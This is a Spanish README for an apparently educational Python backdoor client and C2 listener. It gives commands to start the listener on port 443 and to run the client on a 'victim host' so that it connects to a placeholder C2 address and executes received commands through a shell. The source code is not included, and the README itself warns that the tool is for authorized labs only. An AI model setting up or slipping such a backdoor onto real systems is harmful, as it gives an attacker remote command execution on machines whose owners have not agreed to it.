# Backdoor & Command-and-Control (C2) – Demo educativo

Implementación sencilla de un backdoor (cliente) y un listener (servidor C2) en Python con sockets. El objetivo es mostrar los fundamentos de ejecución remota de comandos y la estructura mínima de un C2.

## Componentes
- `listener.py`: servidor que acepta una conexión y envía comandos al cliente.
- `backdoor_client.py`: cliente que se conecta al C2, ejecuta los comandos recibidos y devuelve la salida.

## Requisitos
- Python 3.8+
- Entorno de laboratorio controlado

## Uso
1) En el host del C2 (Linux):
```bash
python3 listener.py --bind 0.0.0.0 --port 443
```
2) En el host víctima (Windows o Linux, con permisos):
```bash
python3 backdoor_client.py --server <IP_C2> --port 443
```
3) En el C2, introduce comandos en el prompt `>>`. Escribe `exit` para cerrar la sesión.

## Consideraciones
- La comunicación no está cifrada ni autenticada. Es un prototipo con fines educativos.
- Diseñado para redes/laboratorios controlados. No usar en sistemas sin autorización.
- La ejecución de comandos se realiza con `subprocess` y `shell=True`; úsese con cautela en entornos de pruebas.
